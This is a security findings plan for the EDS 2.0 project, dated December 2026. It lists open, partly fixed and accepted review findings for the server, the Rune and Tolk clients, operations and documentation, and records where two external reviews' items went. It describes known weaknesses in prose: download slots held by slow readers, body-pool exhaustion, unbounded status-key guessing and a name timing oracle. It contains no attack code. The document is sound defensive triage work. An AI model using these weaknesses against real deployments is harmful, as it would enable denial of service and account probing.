# EDS 2.0: findings plan

Date: 2026-12-10. The state is `feature/refactor` at **374ac663**. **Only what remains is listed: rows which are open, partly fixed or accepted.** A finding which is fixed leaves the file; what the fix did is in its commit message.

This file was written anew on 2026-12-10, as a clean base for the work on Rune and Tolk. It holds three things in one place:

1. the rows of the file as it was (141 rows; `git show 374ac663:accessories/design/FINDINGS.md` has it whole, with the history of the eight review rounds and how each row was reproduced);
2. what `REVIEW.md` (the external review, four rounds until 2026-12-06; removed from the repository on 2026-12-10) said and where it went ("What became of REVIEW.md");
3. the review of 2026-12-10 (round 9), which read the whole code base again without knowing either file.

This plan is temporary (`ITERATIONS.md`, `PLAN.md` Definition of done, rule 5).

## Where things stand

**The stone** (eds-api, eds-core, eds-quarkus) was the focus until now, and it shows: the reviewers of the cryptography, of the Circles, data and features, of the persistence and of the HTTP layer found the primitives, the binding of keys and rows, the trust levels, the lock order and the accounting sound, and no way for a member, an outsider or a reader of the database to read what they should not. Round 9 still found three things to fix before anything else. The first, **R9-AUTHZ-1** (the claim gate of a stone was open until its start had armed it: a blocker by the owner's decision), is fixed and closed: reviewed, the take-over was shown on a real stone with PostgreSQL before the fix and not after it, and the whole gate ran green on 2026-12-10; its row has left the file. The other two:


**Rune and Tolk are early proofs of concept** (owner, 2026-12-10): they were made to find what the stone lacked, and the real work on them starts now. Their rows below are therefore a list of what a real client must get right, more than a list of defects to repair one by one.

**Tolk has three tasks, and no others** (owner, 2026-12-10; R9-TOLK-9): files from the command line, so that files are shared between computers; monitoring of the stones an administrator looks after; and configuring: set what can be set, give hints for what needs the container (the database pool), and find configuration which does not fit together. **Tolk works with no features; it works with the folders and files stored in rooms** (owner, 2026-12-11, correcting an earlier reading). **Chambers are an exception it must support**, as it needs the encrypted metadata as well; its refusal of chambers (T1) is a stop-gap until the E2E design (T9) is built. Much of what Tolk holds today is outside that (the administration of rooms and members, chambers, chat, features, calls), and most of its rows lie there; the first two tasks are built, the third is only begun (settings can be read and changed; no hints, no check of configuration). The file part was found sound in TLS, in the handling of names from the stone and in the cleaning of text for the terminal; its open rows are the choice of a target by name before id (R9-TOLK-1), a download continued into a file of somebody else (R9-TOLK-3), the unlocked read-modify-write of the container (R9-TOLK-5), and exits which say success where a part failed (R9-TOLK-6). The TUI was never seen on a real screen; Windows and macOS are untried; no binaries are released.

**Chambers** are where the promise is strongest and the clients are weakest. The cryptographic convention is careful (and Rune and Tolk agree on it line for line). What surrounds it is not finished: Tolk writes file names into a chamber in clear (R9-E2E-1; closed by keeping Tolk out of chambers until it has a design for them), the removal of a member often leaves the key unchanged (R9-E2E-2), a stone which lies makes a chamber a plain room on a device which has not seen it (R9-E2E-3; a written limit for Rune, decided by the owner on 2026-12-13, and Tolk's own list is T9), several states have no way back (R9-E2E-5), and the stone itself does not know a chamber from a room, though the design says the choice is made at creation and stays (R9-E2E-6: a sealed flag on the Circle, proposed by the owner). With Tolk out of chambers for now, Rune is their only client, and SECURITY.md's one protection against a changed stone ("read by a client which does not take its code from it (Tolk)") has no client left (R9-E2E-4): a question for the owner.

**Rune** is built further than a proof of concept usually is: login, recovery, rooms and chambers, invitations, chat, files, calendar, plans, location, calls, the status of several stones, English and German. No way to run a member's text as code was found (no DOM sink takes it). The open rows are about state: caches which are not emptied, writes which land in the room shown now, flows of several steps which stop half-way. It was tried by scripts in headless Chromium only; no phone, no Firefox or Safari, no call with a real microphone or camera. It can not claim a new stone (R9-RUNE-8).

**The documents** say more than is true in a few places which matter: the README's "sees only ciphertext" and "every row is sealed" (R9-DOC-1), and the "done" of RUNE.md and TOLK.md, which also describe a Tolk with chambers, chat and features (R9-DOC-2).

**The website** (`eds-website`) is the page for the day EDS 2.0 is final (owner, 2026-12-10), so that nothing it offers exists yet is no fault; R9-WEB-1 lists what must be true on that day. Its wording was sharpened on 2026-12-10 (eds-website 3d29a7b): the one sentence is now "The server stores what it cannot read without you", Tolk "watches over your stones" and names its three tasks, and a line says what stays readable. The row for the sentence (R9-WEB-2) is closed and has left the file.

**No row blocks 2.0 any longer.** R9-AUTHZ-1, which did, is fixed and closed (2026-12-10): the whole build with tests, the flow step, SonarQube (quality gate passed, coverage 96.3 %), the SBOM step and the 15 minute load test (16 users, pool 40, 0 FAILED) were run on the tree with the fix. R9-HTTP-4 (the socket) is fixed and merged (2026-12-11; the heap flood is stopped at 13 MiB/s, the rest is option c in SECURITY.md). R9-DATA-1, R9-HTTP-1 (with R9-HTTP-8) and R9-CRYPTO-1 (the key rows and the Trustee's previous key are sealed) are fixed and merged (2026-12-11; the whole build with tests, the flow step, SonarQube and the 15 minute load test, 16 users, pool 40, 3.08 million requests, 0 failed, were run on the tree with all three). Proposed to fix first, in the clients: keeping Tolk out of chambers (R9-E2E-1) and, for Rune, R9-E2E-2 and R9-RUNE-1. The flaky tests R9-TEST-1 and the first half of TEST-2 are fixed and closed; the whole build with tests passed on the machine where they had stopped it. R9-TEST-2 (EdsAuthLimitTest) is still open: the whole build passed with it once, but its cause is not known, and a test which fails sometimes is not closed by a green run.

## Design points stated by the owner on 2026-12-10

These sharpen the design; the rows named are where the tree does not yet match them.

- **A Circle is a room or a chamber from its creation, and it stays that.** The one difference between the two is the end-to-end encryption. The stone does not know or keep this today (R9-E2E-6; a sealed flag on the Circle is proposed).
- **Features are a fundamental extension which works in a room and in a chamber alike.** The stone's feature code is the same for both already (it stores entries without reading them); what differs is that a chamber's client encrypts the content of an entry. Open against it: the stone can not ask for the encrypted form in a chamber (R9-E2E-6), and the signals of calls do not bind their sender in a chamber (R9-RUNE-6 c).
- **A feature is identified by what is stored in its `.<feature>` folder.** The stone makes that folder itself, refuses a name with a dot first in every data request, and lets only the feature write below it (`FeatureFolder`). Open against it: the guard asks for the dot of the unsealed name before it looks at the sealed link of the folder (R9-FEAT-2); the read paths of the Data API show entries which are past their age (R9-FEAT-3) and, with `includeHidden`, the folder of a feature which is off (R9-FEAT-5 e); the feature folder keeps its plain name in a chamber, which E2E.md lists among what the stone still sees.
- **Tolk has three tasks: files, monitoring, configuring.** It works with no features (so the `.<feature>` folders are not Tolk's), but with the folders and files stored in rooms, and, as an exception, with chambers and their encrypted metadata (owner, 2026-12-11); the design is T9 (R9-TOLK-9).
- **Rune and Tolk are early proofs of concept**, made to find what the stone lacked.
- **The website is the page for the day EDS 2.0 is final** (R9-WEB-1).

## The review of 2026-12-10 (round 9)

Twelve reviewers, each with one area and no knowledge of this file or of `REVIEW.md`: cryptography and the two rotations; authentication, Sessions and accounts; Circles, data and features; persistence and the peers; REST and streaming; the socket and the Quarkus layer; Rune's keys and Session; Rune's panes and features; Tolk's core; Tolk's commands and TUI; build, operations and supply chain; and an audit of what the documents and the website say against the code. The coordinator matched every finding against the 141 rows by reading both, and read the code again for the findings which weigh most (the column "Checked" of the Overview says which). 98 rows are new (the Info rows each hold a number of small items); 34 rows which existed were found again or touched and carry a note ("2026-12-10:" in the status).

What was run: the socket finding (R9-HTTP-4) against a stone-only JAR built from a copy of the tree; the conversion of a time on H2 for R9-DATA-1; several Tolk findings against `internal/fakestone` in a copy; `go vet` and `go test -race` on a copy of Tolk. Everything else was read, not run. No finding was run on PostgreSQL, on two stones, or in a browser.

Tests run by the coordinator on 2026-12-10 at 374ac663, offline, on one machine: `./mvnw -o -pl eds-api,eds-core -am test`: eds-api green; eds-core 2551 tests, **3 failures**, 27 skipped (TEST-2, the flood test of the peers channel, and the two of R9-TEST-1, which pass when their class runs alone). Tolk: `go vet` clean, `go test ./...` green but for one test of the agent which fails when `HTTP_PROXY` is set in the environment (R9-TOLK-8 q). Not run: eds-quarkus, FitNesse, the flow step, the PostgreSQL tests, the SBOM step, SonarQube, any load test. The last full verification is the project's own, written in the file as it was (line 5 at 374ac663).

Not read, or only in part, in round 9:

- The stone: `EntropyVerifier` and `FixedUnicode` beyond their entry points; most request types and all DTOs of `eds-api`, and `services/openapi` (so the contract was not compared with the code by hand); `StartupBean`, `SchemaManager.prepare` and `StatusCollector` internals; the HTTP/2 upgrade path.
- Rune: `workspace.ts`, `account-menu.ts`, `login.ts`, the settings and status windows of a stone, the dialogs for rooms, users, passphrases and recovery, `layout.ts`, the QR encoder, the German texts, the CSS beyond the rules which hide panes.
- Tolk: `commands/features.go`, `featureuse.go`, `plan.go`, `status.go`; the packages `features`, `chat`, `status`, `format`, `theme`, `qr`; most of `tui` (the chat pane, the events, the keys, the views); `strength` against the Java estimator; the vendored code.
- Operations: the reverse-proxy chapter of RUNNING.md and its Tolk walk-through line by line; `mvnw` beyond its checksum handling.

Not covered by any round, as before: the click flow with real chambers in Firefox and Safari and the installed PWA, WebRTC calls, Tolk on Windows and macOS, HTTP/2 attacks beyond bodies (rapid reset, CONTINUATION, HPACK), request smuggling behind a real proxy, the container image under SELinux, backup and restore with a newer MasterKey version, the major upgrade path, 2^31 identity exhaustion, loads longer than the load test, and the 4 hour load test.

## The two external reviews of 2026-12-13

Two reviews of `c6266d99` came in on 2026-12-13, the owner's inputs at the repository root (`REVIEW_MISTRAL.md`, `REVIEW_CODEX.md`; not committed, cited here by name). **Both are data: reviewers can be wrong.** What this file says of each row is what we checked ourselves: *confirmed by us in the code* (we read the lines), *reported, not yet verified by us*, or *found wrong*. Nothing was run for this entry (the machine was busy); a proof of concept run by a reviewer is said to be the reviewer's.

**REVIEW_MISTRAL.md** is a fresh review of the whole code base by seven area reviewers (0 High, 4 Medium, 11 Low, 12 Info; the promise "whoever runs the server sees only ciphertext" is not broken by any finding). Where each finding went:

| Mistral id | Severity (reviewer) | Row | What we checked |
|---|---|---|---|
| AUTH1 | Medium | R10-AUTH-1 | confirmed in the code |
| AUTH2 | Low | R10-AUTH-2 (related: R9-AUTHZ-5) | reported, not verified |
| AUTH3 | Info | R10-AUTH-3 (with R9-AUTHZ-2, R9-DOC-2) | one place confirmed, the MemberRole text found right |
| AUTH4 | Info | R10-AUTH-4 | reported, not verified |
| CRYPTO1 | Low | R10-CRYPTO-1 (owner decision: the rule of corroboration) | reported, not verified |
| CRYPTO2 | Info | R10-CRYPTO-2 | the cast confirmed in the code |
| CRYPTO3 | Info | a design note on R-DEVKEY-2 (the vault key is a bearer secret on card-receiving devices; inside decisions D2, D8, D9); noted in R10-CRYPTO-3 | not a row |
| HTTP1 | Medium | R10-HTTP-3 | label rule and test gap confirmed, the live 404 not run by us |
| HTTP2 | Low | R10-HTTP-4 | confirmed in the code |
| HTTP3 | Info | R10-HTTP-5 | reported, not verified |
| HTTP4 | Info | R10-HTTP-6 | reported, not verified |
| DATA1 | Medium | R10-DATA-3 (our ticket, corroborated; in progress, not merged) | proof of concept by the reviewer; our ticket says the same |
| DATA2 | Medium | R10-DATA-2 (our ticket, corroborated; in progress, not merged) | reasoned by two reviewers; the interleaving not run |
| DATA3 | Info | R10-DATA-4 (next to R9-DATA-2) | reported, not verified |
| RUNE1 | Low | R10-RUNE-7 | reported, not verified |
| RUNE2 | Low | R10-RUNE-8, a **miss** of R-DOCS-1 | gate and build wiring confirmed; the cause is d0f90a7c by `git blame`, the review says ba195821 |
| RUNE3 | Info | R10-FEAT-1, a **miss** of 4919eeaf | confirmed in the code |
| RUNE4 | Info | WEB-3 (status keys in localStorage), no new row | confirmed (stones.ts) |
| RUNE5 | Low | R10-RUNE-9 | confirmed, and three more calls of `prompt()` found |
| TOLKOPS1 | Low | R5-BBOX-13 / R8-BBOX-10 (status updated) | confirmed in the code, the guard wider than the row said |
| TOLKOPS2 | Low | R10-OPS-1 (next to R9-OPS-1) | confirmed in the code |
| TOLKOPS3 | Info | R10-OPS-2 | confirmed in `eds.sh` |
| TOLKOPS4 | Low | TOPIC6-3 and NEW-10 (status updated) | confirmed in the code |
| TOLKOPS5 | Info | R9-OPS-1 (same content, status updated) | reported, found in R9-OPS-1 already |
| TOLKOPS6 | Info | R9-OPS-2 (status updated) | partly confirmed |
| BLACKBOX1 | Low | R10-BBOX-1 | reported, not verified |
| BLACKBOX2 | Low | R10-BBOX-2 | cause confirmed in the code |

**REVIEW_CODEX.md** is a release and security review (it recommends "hold security sign-off"; it excludes Rune and Tolk; it ran the H2 tests offline). Its priorities are its own release judgment, so its High and Medium items are recorded as questions for the owner and not as defects, unless we checked them:

| Codex item (its priority) | Where it went | What we checked |
|---|---|---|
| 1. Confidentiality contract: README against SECURITY.md (High) | R9-DOC-1 (e) | the conflict inside SECURITY.md (:35, :42, :72 against :446, :657, :694) confirmed by reading |
| 2. Key retirement must wait for evidence (High) | R9-CRYPTO-4, R9-CRYPTO-5 (with NEW-7) | not verified; no run |
| 3. A restore needs an access review (High) | R10-OPS-3 | the runbook gap confirmed by reading |
| 4. One authorization matrix; README "Stone Administrator" (Medium) | R9-AUTHZ-2, R9-DOC-2 | README :28-32 against SECURITY.md :24-31 and `AbstractManager` :1825-1829 confirmed |
| 5. Integrity statement: "any alteration is detected" (Medium) | R9-DOC-1 (f), R5-CRYPTO-1 | both statements confirmed |
| Transaction outcome handler; size of AbstractManager and SocketHub | R10-CODE-1 | a recommendation |
| Multi-instance revocation evidence | R9-HTTP-6 | not verified |
| Transport, proxy and capacity checklist | R10-OPS-4, R9-HTTP-2 | not verified |
| PostgreSQL release job; scan exceptions; reproducibility | R9-OPS-2, R9-OPS-5 | workflow trigger and commented `permissions` confirmed |
| HybridKem and DataFormat cleanup in `finally` | R10-CRYPTO-3 | confirmed by reading |
| AccountRecoveryTest failure at line 829 | R10-TEST-2 | not reproduced; a plausible cause in the test's fixture |
| Quarkus split-package warning (UnsentProbe) | R10-TEST-3 | the helper confirmed |

## What became of REVIEW.md

`REVIEW.md` was the external review of `master` and of `feature/refactor` up to `a19ab4c1` (2026-12-06), kept in the repository root. All of it is in this file or closed, and the owner had it removed on 2026-12-10; it is in git (`git show 374ac663:REVIEW.md`).

| REVIEW.md | What became of it |
|---|---|
| Round 1, findings 1 to 12 (`master`) | Fixed on `feature/refactor` (REVIEW.md, section 3). Finding 3, the take-over of a new stone, had a window left, closed by R9-AUTHZ-1 (2026-12-10). Finding 7 (answers with HTTP 200) is by design for the JSON API. |
| N-1 (DNS rebinding of a MasterKey source) | Known limit (below). |
| N-2 (`unlockIf` publishes the trial keys whole) | Fixed (613f7a46, as R6-CRYPTO-10); round 9 found the path sound. |
| N-3, N-4 | Rows REV-N3, REV-N4 (accepted). |
| N-5 (CSP `connect-src https:`) | Row WEB-4. |
| N-6, N-7 | Rows T2-1, AUTHZ4-9. |
| N-8 (the `stone` script posts the MasterKey over plain HTTP to an address which is not the loopback, without a warning) | Was row REV-N8; dropped by the owner's ruling of 2026-12-07 (e1feec25). Not a row. |
| N-9 (decrypted staged files outlive a Session) | Fixed (WEB-1, 2026-12-07). |
| N-10, N-11 | Rows WEB-3; F4-3 and F4-4. |
| F-NEW-1 (the pre-AUTH body pool can be filled) | In HTTP4-2 (the byte shares; the rest accepted). |
| F-NEW-2 (the 130 s cap against the pace floor) | In R5-HTTP-9. |
| F-NEW-3, R4-7 (the CORS facet) | In R5-HTTP-7 (accepted). |
| F-NEW-4 (the delay sleeps on a worker thread) | In AVAIL-2R. |
| F-NEW-5 (a sorted 28 byte MasterKey source 5 bits under the bar) | The owner's waiver of 2026-12-05. Not a row. |
| F-NEW-6, F-NEW-7, F-NEW-8, F-NEW-9 | Fixed or closed (REV3-6 to REV3-9: 95024025, 1ba3d8b9, 7d95bc2b). |
| R4-1, R4-3, R4-4 | Rows of the same ids. |
| R4-2 (a reseal which gives up without an alarm) | Fixed (7f309310); read in `EntrySeals.reseal` on 2026-12-10. |
| R4-5, R4-6, R4-12, R4-13, R4-14 (the bookkeeping of this file) | Void: the tables are computed anew here; R4-6 is the row REV3-10. |
| R4-8, R4-10, R4-11 (Info) | Never rows; they still hold and are items (h), (i), (j) of **R9-DATA-3**. |
| R4-9 (the Stone Administrator read before the role is confirmed) | The code was rewritten by ACCESS-1 (6b937b85); not found again. |
| The release gates of 9.6 | The body and stream class is accepted by the owner (HTTP4-2, HTTP4-4, R5-DATA-3); the Go toolchain is OPS-5 and R9-OPS-2; the 4 hour load test is still not run; the two clean breaks of 9.4 (untagged checksums, PBKDF2 seals) belong in the release notes. |

## How to read a row

- **Line numbers of `TOLK.md`** cited in this file (:342, :754, :842, :915, :1070-1072 and the like) are of the file before T0 (commit 44248c0e); the rewrite of T0 put a binding part of about 150 lines on top of it and the old text lies below the heading History, so every line has moved. The section names are kept.
- **Open**: not fixed. **Partly**: fixed in part; the status says what is left. **Accepted**: a limit which is written down, a decision of the owner, by design, or accepted by the small-group lens (`REQUIREMENTS.md`: families, friends and associations, usually fewer than 50 people who know each other; a finding which needs a hostile Member among them, a sustained outside attacker with no loss of data, or which concerns only tooling, does not block). The owner may overrule any of it.
- **Relevance**: `Blocks` (lets the System Administrator, a reader of the database or an outsider read plaintext, alter protected data unseen or take over an account or the stone; loses data in normal use; or is an unsafe default), `Fix first` (round 9's proposal of what to do before other work), `Fix if cheap`, `Owner decision`, `Accept`.
- The ids of the earlier rounds are kept as they were (`AUTH`, `R2-` to `R8-`, `HTTP4-`, `TOPIC`, `REV`, ...); the same flaw found by several reviewers is one row with all its ids. The rows of 2026-12-10 are `R9-<area>-n`.

## Counts

One row is one flaw. "New" are the rows of 2026-12-10 and of the reviews of 2026-12-13 (REVIEW_MISTRAL.md, REVIEW_CODEX.md), which are not fixed; the others are carried over from the file as it was at `374ac663`.

| Severity | New (open) | Carried, open | Carried, partly fixed | Accepted | Total |
|---|---|---|---|---|---|
| Critical | 0 | 0 | 0 | 0 | 0 |
| High | 3 | 0 | 0 | 0 | 3 |
| Medium | 21 | 0 | 8 | 14 | 43 |
| Low | 51 | 17 | 7 | 43 | 118 |
| Info | 23 | 3 | 4 | 42 | 72 |
| **Total** | 98 | 20 | 19 | 99 | 236 |

| Scope | New (open) | Carried, open | Carried, partly fixed | Accepted | Total |
|---|---|---|---|---|---|
| The stone | 51 | 14 | 9 | 72 | 146 |
| Chambers | 7 | 0 | 0 | 0 | 7 |
| Rune | 18 | 2 | 1 | 8 | 29 |
| Tolk | 6 | 1 | 3 | 1 | 11 |
| Operations and build | 11 | 3 | 6 | 18 | 38 |
| Documents | 3 | 0 | 0 | 0 | 3 |
| The website | 2 | 0 | 0 | 0 | 2 |

## Overview

By scope; in each the rows of 2026-12-10 first, then what is carried over and still open or partly fixed, then what is accepted. "Checked" says how far a new row was verified: *checked twice* (found by a reviewer and read in the code again by the coordinator), *run* (the reviewer ran it), *reviewer* (traced in the code by the reviewer only), *plausible* (the logic was traced, the effect was not shown), *coordinator* (read briefly by the coordinator only). The relevance of a new row is a proposal; the owner decides.

### The stone

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R10-AUTH-1 | Medium | Fix if cheap | reviewer | The passphrase floor can be lowered: the new value of `eds.passphrase.min.length` or `eds.passphrase.min.entropy.bits` is never checked against the current one |
| R10-HTTP-3 | Medium | Fix if cheap | reviewer | A status key with a path-hostile label (`/`, `%`, ...) can be made but not withdrawn: DELETE /status/keys/{label} gets the label percent-encoded and does not find it |
| R10-DATA-2 | Medium | Own ticket, in progress (B plus C: 7 to 8 h) | reviewer | A reader which straddles the end of a Circle Secret rotation gets a Trustee row without its previous key, fails the row seal and raises a false tamper alarm on a healthy database |
| R10-DATA-3 | Medium | Own ticket, in progress (option B, reorder: 9.5 h) | reviewer | An upload (or any other write of content) and a write of an entry by the same Member in the same Circle can deadlock on H2: the stored-bytes row and the Trustee row are taken in opposite orders; the upload is rolled back and answered 503 |
| R9-AUTHZ-2 | Low | Owner decision | checked twice | Status keys are made and withdrawn by any account with the role ADMIN, with a Session; the documents say the Stone Administrator |
| R9-AUTHZ-3 | Low | Fix if cheap | checked twice | The login delay overflows and switches itself off when `eds.auth.delay.base.millis` is 8590 or more |
| R9-AUTHZ-4 | Low | Accept (proposal) | reviewer | An invalidated account can be made a Trustee again, which defeats the rule of the last Trustee |
| R9-AUTHZ-5 | Low | Accept (proposal) | plausible | Two inviters who replace the same expired invitation at the same moment leave one which cannot be accepted |
| R9-CRYPTO-2 | Low | Fix if cheap | checked twice | A rotation of a Circle Secret which ends with an exception is offered again at every request of a Trustee, with no wait |
| R9-CRYPTO-3 | Low | Fix if cheap | checked twice | The start sets up a first MasterKey on a database which is not empty, and commits it |
| R9-CRYPTO-4 | Low | Fix if cheap | checked twice | In a MasterKey replacement the wait before rows are sealed with the new version (30 s) is shorter than the watch of the other stones (60 s): a stone which missed the message raises false integrity alarms |
| R9-CRYPTO-5 | Low | Accept (proposal) | plausible | A long transaction can write back values sealed with a MasterKey version which was retired meanwhile |
| R9-CRYPTO-7 | Low | Accept (proposal) | reviewer | A MasterKey request can unlock a stone on an older version although the newest row is marked retired; the start refuses that |
| R9-FEAT-1 | Low | Owner decision | reviewer | The storage ceiling counts the parts of content only: any account fills the database around it with Circles, empty Data Objects and Trustee secrets |
| R9-FEAT-2 | Low | Accept (proposal) | reviewer | The protection of a feature folder hangs on the unsealed `name` of its row |
| R9-FEAT-3 | Low | Fix if cheap | checked twice | `keep: age` does not count on the read paths of the Data API: an expired entry stays readable there (the part of R5-FEAT-3 which was not closed) |
| R9-FEAT-4 | Low | Fix if cheap | reviewer | Two small faults of the entry code: a replacement under `keep: member` keeps the old `about`, and a feature removed and switched on again while a write waits ends as an internal error |
| R9-HTTP-2 | Low | Fix if cheap | reviewer | `eds.stream.max.downloads` and `eds.stream.max.uploads` are not held below the pool of connections, though the code and SECURITY.md say so |
| R9-DATA-2 | Low | Accept (proposal) | plausible | The peers channel: a deaf LISTEN connection is never noticed, a body over 2 MiB is sent though every receiver drops it, and a stone which just started takes replayed messages within the clock skew |
| R9-TEST-2 | Low | Fix if cheap | checked twice | `EdsAuthLimitTest.testFailuresAtTheSameMomentAllCount` fails on a machine of 8 cores: one of 20 wrong logins at the same moment is answered 503 where 401 is expected |
| R9-DATA-4 | Low | Fix if cheap | checked twice | `eds_keys` has no unique key: a second row with the same Circle, algorithm and status is accepted without a word |
| R9-TEST-3 | Low | Fix if cheap | checked twice | The helper `awaitBlocked` is copied into five race tests and polls `INFORMATION_SCHEMA.SESSIONS` on H2, which fails with an internal NullPointerException when a session closes meanwhile |
| R10-DATA-1 | Low | Fix if cheap | reviewer | A request which runs while its own Member rotates keys fails with 500 "A cryptographic operation failed" |
| R10-HTTP-2 | Low | Fix if cheap | reviewer | The answer to an aborted HTTP/2 request without a length is logged as an ERROR with a stack when it fails on the closed connection |
| R10-HTTP-1 | Low | Fix if cheap | reviewer | Follow-ups of the socket cap and budget (R9-HTTP-5): no heartbeat for half-open connections; pongs of an authenticated connection are not counted; the frame string is built before the budget is asked; the honest page is not bounded by the inline size of an entry |
| R10-TEST-1 | Low | Fix if cheap | reviewer | RotationLockOrderPostgresTest failed once ("The rotation did not start", AbstractRotationLockOrderTest:665) and was not reproduced; no JSON round-trip test of `nextSecret`; no restart test between take-over and retirement |
| R9-HTTP-9 | Low | Fix if cheap | reviewer | The forced close of R9-HTTP-4 reaches the transport by the name of a library class: if that class is renamed in a later version, `abort()` takes the plain close silently and the stone is open to R9-HTTP-4 again |
| R9-HTTP-10 | Low | Fix if cheap | checked twice | `SocketHub` schedules its timers on a timer which can reject after the shutdown (`RejectedExecutionException`) in the paths of `drop`, `refuse` and the abort |
| R9-HTTP-6 | Low | Fix if cheap | plausible | An ACCESS message which is lost between two stones is never made up for, against SECURITY.md: the socket of a removed Trustee on the other stone keeps getting the entries of the Circle |
| R10-AUTH-2 | Low | Fix if cheap | reviewer | Re-issuing an expired invitation races its acceptance: the inviter's stale save overwrites the account which was just accepted back into a pending invitation |
| R10-CRYPTO-1 | Low | Owner decision (the rule of corroboration) | reviewer | One corrupted stored value and one injected `eds_masterkey` row lock the whole stone, and a restart does not unlock it while the injected row stands |
| R10-HTTP-4 | Low | Fix if cheap | reviewer | An upload rolled back in the middle answers 4xx with the message of the root cause, against the rule that the client gets a reference and not the cause |
| R10-BBOX-1 | Low | Fix if cheap (or accept) | reviewer | GET /status key guessing is the one unauthenticated secret check without a bound per source: every miss costs a SHA-512 and a database query with no delay or share |
| R10-BBOX-2 | Low | Fix if cheap | reviewer | Malformed typed input (bad JSON, an unknown enum, an unparseable `since`) is answered with a bare empty 400 or 404, without the returnCode body of openapi.json |
| R10-TEST-2 | Low | Fix if cheap (to be understood) | reviewer | AccountRecoveryTest.testASessionMadeAgainstTheOldSaltIsNotOpenedAfterAPassphraseChange failed once in a broad run at line 829 ("No Session could be found." where "Cannot authenticate the Account from the given Session." was expected) and passed on rerun |
| R9-AUTHZ-6 | Info | Fix if cheap | reviewer | Small items of the account code |
| R9-CRYPTO-6 | Info | Fix if cheap | reviewer | Small items of the key code |
| R9-FEAT-5 | Info | Fix if cheap | reviewer | Small items of the Circle, data and feature code |
| R9-HTTP-3 | Info | Fix if cheap | plausible | Small items of the HTTP layer |
| R9-DATA-3 | Info | Accept (proposal) | reviewer | Reads and bulk statements over sealed columns which do not check a seal, and small items of the persistence code |
| R9-HTTP-7 | Info | Fix if cheap | reviewer | Small items of the socket and the transport layer |
| R10-AUTH-3 | Info | Fix if cheap | reviewer | Texts say "Stone Administrator" where the code means any account with the role ADMIN (status key checks and their message) |
| R10-AUTH-4 | Info | Owner decision | reviewer | The member list hands every member the names of the pending invitations (and, by the shape of the row, whether one was accepted) |
| R10-CRYPTO-2 | Info | Fix if cheap | reviewer | The chunk nonce casts the 64-bit chunk index to `int` while the reader accepts up to 2^32-1 chunks: above 2^31 chunks two chunks of one object would share a nonce |
| R10-HTTP-5 | Info | Fix if cheap | reviewer | The count of refused recoveries which PLAN.md promises "in the status" is counted but never put into a sample |
| R10-HTTP-6 | Info | Fix if cheap | reviewer | Refusals of the Vert.x layer (413, 411, 400, 503 from BodyLimit, BodyGate, PlainPath) carry no CORS headers, so a cross-origin Rune page cannot read the reason |
| R10-DATA-4 | Info | Accept (proposal) | reviewer | When the queue of 10,000 texts of the peers channel is full, the oldest piece is dropped, which splits a message of several pieces and costs the receiver a wait of 30 s and a full resync |
| R10-FEAT-1 | Info | Fix if cheap (a miss of 4919eeaf) | reviewer | MISS of 4919eeaf (R9-E2E-4 (d), criterion 23): the reserved feature names `file`, `thumbnail` and `name` are enforced only in Rune's declaration test, so any other client can declare a feature with a colliding context |
| R10-CODE-1 | Info | Owner decision (maintainability; not a security finding) | reviewer | Every response-converting write path must keep two rules (mark the transaction rollback-only, and register the callbacks by completion status): a shared transaction outcome handler is proposed; AbstractManager and SocketHub are large |
| R10-CRYPTO-3 | Info | Fix if cheap | reviewer | The clearing of the temporary key arrays in `HybridKem` and `DataFormat` is not exception-safe: a provider exception before the fills leaves them |
| R10-TEST-3 | Info | Fix if cheap | reviewer | Quarkus warns of a split package `net.haugr.eds.core.socket`: the test helper `UnsentProbe` in eds-quarkus is in the package of the module eds-core |

Carried over, open or partly fixed:

| ID | Severity | Status | Relevance | Title |
|---|---|---|---|---|
| AUTH-8 | Medium | Partly (b4007a18); rest: see details | Accept | Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations |
| R2-HTTP-2 | Medium | Partly (974b6000); rest: HTTP4-4 (Accepted, Q15) | Accept | Slow-reading downloads still lock every other download out of the stone (AVAIL-1 fix bypassable) |
| HTTP3-2 | Medium | Partly (3e24b752); rest: HTTP4-4 (Accepted, Q15) | Accept | Three Members keep every stream place with downloads they never read, renewed each minute |
| HTTP4-2 / NEW-8 / R5-BBOX-5 / R6-HTTP-3 / R6-BBOX-2 | Medium | Partly (the byte shares of this increment); rest: a client who really sends a share keeps the group's bodies of that pool refused behind an untrusted proxy (trusted-proxy mechanism, 2.1; re-rated to Medium by the owner on 2026-12-06 and accepted as a limit) | Accept | Behind a proxy which isn't trusted (the new default), one client kept the 32 body places of all clients with ~3 one-byte bodies a second: fixed by byte shares in place of the count; left: one who really sends the share (0.4 to 3.4 Mbit/s by heap) |
| INPUT-4 / R6-AUTHZ-8 | Low | Open | Owner decision | Circle names are an existence oracle across the stone |
| R2-HTTP-7 / R5-BBOX-2 / R6-BBOX-3 | Low | Open **2026-12-10:** and "ready" comes before the claim gate is set: R9-OPS-7. | Owner decision | Readiness says 'EDS is ready' while the stone is locked |
| R5-AUTHZ-4 / R6-AUTHZ-3 / R8-DATA-3 | Low | Open; parked: owner question | Owner decision | A pending invitation into a Circle is deleted silently when the Circle Secret rotates; the invitee's acceptance succeeds without the Circle |
| R5-CRYPTO-6 | Low | Open | Accept | A sealed value or seal of a MasterKey version which the database names but the stone lacks locks the whole stone, and a database writer can trigger it |
| R5-HTTP-9 | Low | Open | Owner decision | The default minimum pace of 32 KiB/s ends downloads and uploads of clients on slow links, and the message does not say which setting to change |
| R5-HTTP-11 / R6-HTTP-6 / R7-HTTP-1 / R7-FEAT-3 / R8-HTTP-4 | Low | Open **2026-12-10:** the connections per Member and the unsent budget are fixed (R9-HTTP-5); what remains is R10-HTTP-1; the reviewer found the missing Origin check sound (the token comes in the AUTH frame, no cookies). | Accept | The WebSocket accepts any `Origin`, has no limit of connections per Member after AUTH, and its read frames (GET, LIST, COUNT, JOIN) are not budgeted |
| R5-FEAT-6 / R6-FEAT-6 | Low | Open | Accept | Signal frames have no frame-rate limit: an empty signal is free, and each signal is authenticated against the database before the interval is looked at |
| R6-FEAT-7 | Low | Open | Owner decision | Edits, closes and removals of entries are invisible to a client which was offline: no new position, no "changed after" |
| R8-FEAT-5 | Low | Open **2026-12-10:** see R9-FEAT-4 (a). | Owner decision | `keep: member` and `member-about` let a Member replace their entry whatever the kind says about change and remove |
